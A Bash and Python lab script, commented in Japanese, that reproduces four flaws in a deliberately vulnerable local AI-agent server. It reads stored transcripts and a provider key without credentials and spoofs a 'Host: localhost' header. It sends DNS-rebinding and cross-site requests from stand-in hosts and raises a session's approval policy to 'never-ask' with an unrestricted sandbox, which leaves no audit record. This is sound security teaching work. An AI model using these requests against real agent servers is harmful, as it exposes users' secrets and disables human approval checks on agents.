#!/usr/bin/env bash
# 脆弱な main ブランチで、4つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
# 対象は、このリポジトリの docker compose で起動した教材用の架空アプリだけ。
# コマンドの「実行」は模擬で、コンテナの中に印のファイルが作られるだけ。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-48280}"
BASE_URL="http://127.0.0.1:${PORT}"
export LAB_PORT_EFFECTIVE="$PORT"

for cmd in curl python3 docker; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: ${cmd}" >&2
    exit 1
  fi
done

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json
try:
    d = json.load(sys.stdin)
except ValueError:
    sys.exit(1)
sys.exit(0 if isinstance(d, dict) and d.get("service") == "jusnity-loopback-agent-lab" and d.get("seed") == "agent-lab-v1" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-loopback-agent-lab is not ready on ${BASE_URL}. Run 'docker compose up -d --build' first (or another service uses this port)." >&2
  exit 1
fi
if ! docker compose exec -T lan-peer node -e 'process.exit(0)' >/dev/null 2>&1; then
  echo "ERROR: the lan-peer container is not running. Run 'docker compose up -d --build' first." >&2
  exit 1
fi

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT
cat > "$TMP_DIR/labhttp.py" <<'PY'
import http.client
import json
import os
import subprocess

PORT = int(os.environ["LAB_PORT_EFFECTIVE"])
HOST_HDR = f"127.0.0.1:{PORT}"
SECRET_MARK = "labkey-DEMO-7Q4X"
TRANSCRIPT_MARK = "TRANSCRIPT-LAB-0142"

NODE_PROBE = r"""
const http = require('http');
const o = JSON.parse(process.env.PROBE);
const req = http.request({ host: o.target, port: o.port, path: o.path, method: o.method, headers: o.headers }, (res) => {
  let d = '';
  res.setEncoding('utf8');
  res.on('data', (c) => { d += c; });
  res.on('end', () => console.log(JSON.stringify({ status: res.statusCode, raw: d })));
});
req.on('error', (e) => console.log(JSON.stringify({ status: -1, raw: '', error: String(e && e.message) })));
req.setTimeout(5000, () => req.destroy(new Error('timeout')));
if (typeof o.body === 'string') req.write(o.body);
req.end();
"""


def _decode(raw):
    try:
        return json.loads(raw) if raw else None
    except ValueError:
        return raw


def host_call(method, path, *, host=None, headers=None, body=None, json_body=None):
    """ホスト（127.0.0.1 の公開ポート）から送る。Host ヘッダーは任意に指定できる。"""
    h = {"Host": host or HOST_HDR}
    if json_body is not None:
        body = json.dumps(json_body)
        h["Content-Type"] = "application/json"
    h.update(headers or {})
    data = body.encode("utf-8") if isinstance(body, str) else body
    conn = http.client.HTTPConnection("127.0.0.1", PORT, timeout=5)
    try:
        conn.request(method, path, body=data, headers=h)
        r = conn.getresponse()
        raw = r.read().decode("utf-8", "replace")
        status = r.status
    except (OSError, http.client.HTTPException) as e:
        return {"status": -1, "raw": "", "body": None, "error": str(e)}
    finally:
        conn.close()
    return {"status": status, "raw": raw, "body": _decode(raw)}


def container_call(service, method, path, *, host, headers=None, json_body=None):
    """コンテナの中から送る。agent は同じ機械の別プロセス（127.0.0.1）、lan-peer はネットワーク側の端末。"""
    target = "127.0.0.1" if service == "agent" else "agent"
    h = {"Host": host}
    body = None
    if json_body is not None:
        body = json.dumps(json_body)
        h["Content-Type"] = "application/json"
    h.update(headers or {})
    spec = {"target": target, "port": 8080, "path": path, "method": method, "headers": h, "body": body}
    p = subprocess.run(
        ["docker", "compose", "exec", "-T", "-e", "PROBE=" + json.dumps(spec), service, "node", "-e", NODE_PROBE],
        capture_output=True, text=True, timeout=60,
    )
    lines = p.stdout.strip().splitlines()
    if p.returncode != 0 or not lines:
        return {"status": -2, "raw": "", "body": None, "error": (p.stderr or p.stdout)[-300:]}
    try:
        out = json.loads(lines[-1])
    except ValueError:
        return {"status": -2, "raw": "", "body": None, "error": lines[-1][:300]}
    out["body"] = _decode(out.get("raw", ""))
    return out
PY
export PYTHONPATH="$TMP_DIR"

python3 - <<'PY'
import json
import subprocess
import sys

import labhttp as h

SECRET, TRANSCRIPT, PORT = h.SECRET_MARK, h.TRANSCRIPT_MARK, h.PORT


def fail(msg):
    sys.exit(f"FAIL: {msg}")


print("=== [1] Layer 1: no authentication; a loopback Host header is treated as local authority ===")
# 1-a 資格情報を何も付けずに、ホストから保存された会話を読む
r = h.host_call("GET", "/api/conversations")
if r["status"] != 200 or TRANSCRIPT not in r["raw"]:
    fail(f"expected unauthenticated read of stored conversations to succeed, got HTTP {r['status']}")
print(f"REPRODUCED 1-a: no credentials -> GET /api/conversations HTTP {r['status']} (stored transcripts returned)")

# 1-b 同じ機械の別プロセス（サンドボックスの中で動くツールに見立てる）が 127.0.0.1 から資格情報なしで操作する
r = h.container_call("agent", "POST", "/api/sessions", host="127.0.0.1:8080", json_body={"title": "from-local-tool"})
if r["status"] != 201:
    fail(f"expected a local tool process to create a session without credentials, got HTTP {r['status']} {r.get('error', '')}")
r = h.container_call("agent", "GET", "/api/settings/credentials", host="127.0.0.1:8080")
if r["status"] != 200 or SECRET not in r["raw"]:
    fail(f"expected a local tool process to read the stored provider key, got HTTP {r['status']} {r.get('error', '')}")
print("REPRODUCED 1-b: a local tool process (127.0.0.1) created a session and read the stored provider key without credentials")

# 1-c ネットワーク側の端末：本来の Host では特権の操作が 403 になるが、Host を localhost と偽ると通る
r = h.container_call("lan-peer", "GET", "/api/settings/credentials", host="agent:8080")
if r["status"] != 403:
    fail(f"expected the privileged method to refuse a non-loopback Host (403), got HTTP {r['status']} {r.get('error', '')}")
r = h.container_call("lan-peer", "GET", "/api/settings/credentials", host="localhost")
if r["status"] != 200 or SECRET not in r["raw"]:
    fail(f"expected a spoofed 'Host: localhost' to unlock the privileged method, got HTTP {r['status']} {r.get('error', '')}")
print("REPRODUCED 1-c: from the network side, Host 'agent:8080' -> 403, spoofed Host 'localhost' -> 200 with the provider key")

print("=== [2] Layer 2: no browser-origin fence (Host / Origin allow-list, JSON media type) ===")
# 2-a text/plain の POST（ブラウザが事前確認なしで送れる「単純な」要求）でも処理される
r = h.host_call("POST", "/api/sessions", body=json.dumps({"title": "text-plain"}), headers={"Content-Type": "text/plain"})
if r["status"] != 201:
    fail(f"expected a text/plain POST to be processed, got HTTP {r['status']}")
print(f"REPRODUCED 2-a: POST /api/sessions with Content-Type text/plain -> HTTP {r['status']} (session created)")
# 2-b DNS の再割り当てで届く要求に見立てた、外部の名前の Host と Origin
evil = f"rebind.example.invalid:{PORT}"
r = h.host_call("GET", "/api/conversations", host=evil, headers={"Origin": f"http://{evil}"})
if r["status"] != 200 or TRANSCRIPT not in r["raw"]:
    fail(f"expected a request with an external Host/Origin to be served, got HTTP {r['status']}")
print(f"REPRODUCED 2-b: Host/Origin '{evil}' -> HTTP {r['status']} (transcripts returned)")
# 2-c 別のサイトの Origin からの JSON の POST
r = h.host_call("POST", "/api/sessions", json_body={"title": "cross-site"}, headers={"Origin": "http://evil.example.invalid", "Sec-Fetch-Site": "cross-site"})
if r["status"] != 201:
    fail(f"expected a cross-site POST to be processed, got HTTP {r['status']}")
print(f"REPRODUCED 2-c: Origin 'http://evil.example.invalid' (Sec-Fetch-Site: cross-site) -> HTTP {r['status']}")

print("=== [3] Layer 3: connections from the network side are served ===")
r = h.container_call("lan-peer", "GET", "/api/conversations", host="127.0.0.1:8080")
if r["status"] != 200 or TRANSCRIPT not in r["raw"]:
    fail(f"expected a request from another device on the network to be served, got HTTP {r['status']} {r.get('error', '')}")
print(f"REPRODUCED 3: a request from the lan-peer container (another device) -> HTTP {r['status']} (transcripts returned)")

print("=== [4] Layer 4: approval policy can be escalated through the API and nothing is recorded ===")
r = h.host_call("POST", "/api/sessions", host="localhost", json_body={"title": "escalation"})
if r["status"] != 201 or not isinstance(r["body"], dict):
    fail(f"expected session creation, got HTTP {r['status']}")
sid = r["body"]["id"]
r = h.host_call("POST", f"/api/sessions/{sid}/policy", host="localhost", json_body={"approval_mode": "never-ask", "sandbox": "unrestricted"})
if r["status"] != 200 or not isinstance(r["body"], dict) or r["body"].get("approval_mode") != "never-ask" or r["body"].get("sandbox") != "unrestricted":
    fail(f"expected the approval policy to be escalated, got HTTP {r['status']} {r['raw'][:200]}")
r = h.host_call("POST", "/api/commands/run", host="localhost", json_body={"session_id": sid, "command": "lab-demo-escalated-run"})
if r["status"] != 200 or not isinstance(r["body"], dict) or r["body"].get("status") != "completed":
    fail(f"expected the command to run without any approval, got HTTP {r['status']} {r['raw'][:200]}")
cid = r["body"]["id"]
p = subprocess.run(["docker", "compose", "exec", "-T", "agent", "cat", f"/app/data/markers/{cid}.json"], capture_output=True, text=True, timeout=60)
if p.returncode != 0 or '"unrestricted"' not in p.stdout:
    fail(f"expected the marker file for {cid} with sandbox 'unrestricted' (rc={p.returncode})")
print(f"REPRODUCED 4-a: approval_mode never-ask + sandbox unrestricted -> command {cid} completed without approval (marker file created)")
p = subprocess.run(["docker", "compose", "exec", "-T", "agent", "cat", "/app/data/audit/approval-audit.jsonl"], capture_output=True, text=True, timeout=60)
if p.returncode != 0:
    fail(f"could not read the audit log (rc={p.returncode})")
policy_rows = [ln for ln in p.stdout.splitlines() if sid in ln and "policy" in ln]
if policy_rows:
    fail(f"expected no audit record for the policy change, found {len(policy_rows)}")
print("REPRODUCED 4-b: the policy escalation left no record in /app/data/audit/approval-audit.jsonl")
print("ALL VULNERABILITY REPRODUCTION CHECKS PASSED")
PY
